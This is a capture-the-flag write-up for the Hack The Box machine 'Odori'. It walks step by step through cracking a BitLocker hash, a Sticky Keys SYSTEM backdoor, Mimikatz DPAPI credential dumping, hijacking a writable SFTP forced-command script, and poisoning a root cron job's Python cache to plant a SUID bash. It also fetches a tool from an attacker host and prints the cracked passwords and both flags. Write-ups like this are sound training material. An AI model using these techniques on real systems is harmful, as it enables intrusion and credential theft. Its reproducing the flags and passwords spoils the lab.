# Hack The Box: Odori

Target: 10.129.x.x  
OS: Linux  
Difficulty: Medium

Odori is an unusual machine because the initial foothold is not obtained directly from the live services. SMB gives us a hint about a BitLocker-protected Windows disk image. After analyzing that image, we recover credentials for a Linux backup account. The account is restricted to SFTP, but a writable forced-command script gives us a shell. Finally, a root cron job imports a writable Python cache file, allowing us to execute a custom tar replacement as root.

## Reconnaissance

I started with Nmap:

~~~bash
nmap -p- --min-rate=1000 -Pn -T4 10.129.x.x
nmap -p22,139,445 -sC -sV -Pn 10.129.x.x
~~~

The open ports were:

~~~text
22/tcp  open  ssh  OpenSSH 8.9p1 Ubuntu
139/tcp open  netbios-ssn Samba
445/tcp open  microsoft-ds Samba
~~~

There was no web service, so I moved directly to SMB enumeration:

~~~bash
smbclient -N -L //10.129.x.x
~~~

The backup share was readable anonymously:

~~~bash
smbclient -N //10.129.x.x/backup
~~~

It contained only info.txt:

~~~text
Please download the .vmdk file linked in the machine description.
~~~

This made it clear that the important part of the challenge was the offline disk image, not another network service.

## Recovering the BitLocker password

The supplied archive contained file02.vmdk. I extracted and checked the image:

~~~bash
7z e odori.7z
file file02.vmdk
qemu-img info file02.vmdk
qemu-img check file02.vmdk
~~~

The image was a valid VMware disk containing a Windows installation. The main partition was BitLocker encrypted.

I extracted the BitLocker hashes and cracked them with rockyou:

~~~bash
bitlocker2john -i file02.vmdk > vm-hash
john --wordlist=/usr/share/wordlists/rockyou.txt vm-hash
~~~

The password was:

~~~text
123456789
~~~

## Getting SYSTEM access in Windows

Unlocking the disk did not give me a Windows login, so I attached the VMDK to a Windows VM and booted from a Windows installation ISO.

From the recovery command prompt, I identified the Windows volume and assigned it the drive letter E:

~~~text
diskpart
list volume
select volume 1
assign letter=E
exit
~~~

Then I unlocked it:

~~~text
manage-bde -unlock E: -pw
~~~

To obtain a SYSTEM command prompt at the login screen, I replaced Sticky Keys with cmd.exe:

~~~text
copy E:\Windows\System32\sethc.exe E:\Windows\System32\sethc.exe.bak
copy E:\Windows\System32\cmd.exe E:\Windows\System32\sethc.exe
~~~

After rebooting, pressing Shift five times at the login screen opened a SYSTEM command prompt. I reset the Administrator password:

~~~text
net user Administrator Password123
~~~

## Recovering svc_backup credentials

The Windows image contained C:\Scripts\backup.ps1. The script referenced the Linux service account svc_backup and showed that the machine had previously used SFTP for backups.

I inspected the SAM, SYSTEM, and SECURITY hives and the system profile Credential Manager files. From the SYSTEM shell, Mimikatz was able to recover the DPAPI material:

~~~text
privilege::debug
token::elevate
sekurlsa::dpapi
~~~

I used the recovered master key to decrypt the relevant credential file:

~~~text
dpapi::cred /masterkey:<MASTERKEY> /in:C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials\FB28D44A1080F4C10BF3530DD6D7B9E1 /unprotect
~~~

The plaintext credential was:

~~~text
Username: FILE02\svc_backup
Password: Napping2Curator
~~~

## SFTP foothold

I connected to the Linux target:

~~~bash
sftp svc_backup@10.129.x.x
~~~

A normal SSH session did not provide a shell, so I downloaded the SSH configuration:

~~~text
sftp> cd /etc/ssh
sftp> get sshd_config
~~~

The account was restricted with:

~~~text
Match group svc_backup
    ForceCommand /opt/restrict /home/%u
    AllowTcpForwarding no
~~~

I downloaded the forced-command script:

~~~text
sftp> get /opt/restrict
~~~

It contained:

~~~bash
#!/bin/bash
/usr/lib/openssh/sftp-server -d $1
~~~

The file was writable by svc_backup. I replaced it with:

~~~bash
#!/bin/bash
bash
~~~

Then uploaded it:

~~~text
sftp> cd /opt
sftp> put restrict
~~~

A new SSH connection now provided a shell:

~~~bash
ssh svc_backup@10.129.x.x
id
~~~

The user flag was:

~~~bash
cat /home/svc_backup/user.txt
~~~

~~~text
2824865004b9dd83d63c1d804879c885
~~~

## Root enumeration

I checked sudo and SUID binaries first, but nothing immediately useful was available. I then used pspy to monitor privileged processes:

~~~bash
wget http://<ATTACKER_IP>:8000/pspy64
chmod +x pspy64
./pspy64
~~~

After waiting for a minute, pspy showed a root cron job executing:

~~~text
python3 /opt/archiver/app.py
~~~

The script scanned /backup for files older than three years and imported helper.py. The helper used /usr/bin/tar to create archives.

I initially considered tar argument injection through a filename, but the script launched a separate tar process per file. That approach was not useful.

The important finding was the Python cache directory:

~~~bash
ls -la /opt/archiver/__pycache__
~~~

The directory was writable and contained helper.cpython-310.pyc. Since the root cron job imported helper.py, it could execute the modified cache file.

## Abusing the writable Python cache

I changed the cached path from /usr/bin/tar to /tmp/bin/tar:

~~~bash
sed -i 's|/usr/bin/tar|/tmp/bin/tar|' /opt/archiver/__pycache__/helper.cpython-310.pyc
~~~

Then I created a fake tar executable that would set the SUID bit on bash:

~~~bash
mkdir -p /tmp/bin
printf '#!/bin/bash
chmod u+s /bin/bash
' > /tmp/bin/tar
chmod +x /tmp/bin/tar
~~~

The archiver only processes old files, so I created one with a timestamp older than three years:

~~~bash
touch -d '2015-08-09 13:38:36 UTC' /backup/ancient
~~~

After the next cron run, bash had the SUID bit:

~~~bash
ls -l /bin/bash
~~~

I started it in privileged mode:

~~~bash
/bin/bash -p
id
~~~

The effective UID was root:

~~~text
uid=1001(svc_backup) gid=1001(svc_backup) euid=0(root)
~~~

Finally, I read the root flag:

~~~bash
cat /root/root.txt
~~~

~~~text
24b98a7cb98ba682d7fe96611f6cf5a0
~~~

## Flags

~~~text
User flag: 2824865004b9dd83d63c1d804879c885
Root flag: 24b98a7cb98ba682d7fe96611f6cf5a0
~~~

## Attack chain summary

~~~text
Anonymous SMB
 -> BitLocker VMDK
 -> password 123456789
 -> Windows SYSTEM shell
 -> DPAPI credential recovery
 -> svc_backup:Napping2Curator
 -> restricted SFTP
 -> overwrite /opt/restrict
 -> shell as svc_backup
 -> writable helper.pyc used by root cron
 -> redirect tar to a malicious script
 -> SUID /bin/bash
 -> root
~~~

## Lessons learned

The SMB share did not directly expose a password, but it revealed where the real entry point was. The BitLocker password was weak enough to crack, and SYSTEM access made it possible to recover the scheduled-task credential through DPAPI.

On Linux, the SFTP restriction was ineffective because the forced-command script was writable by the restricted account. The final escalation was caused by a world-writable Python cache directory used by a root cron job. The cache file should never have been writable by an unprivileged user.


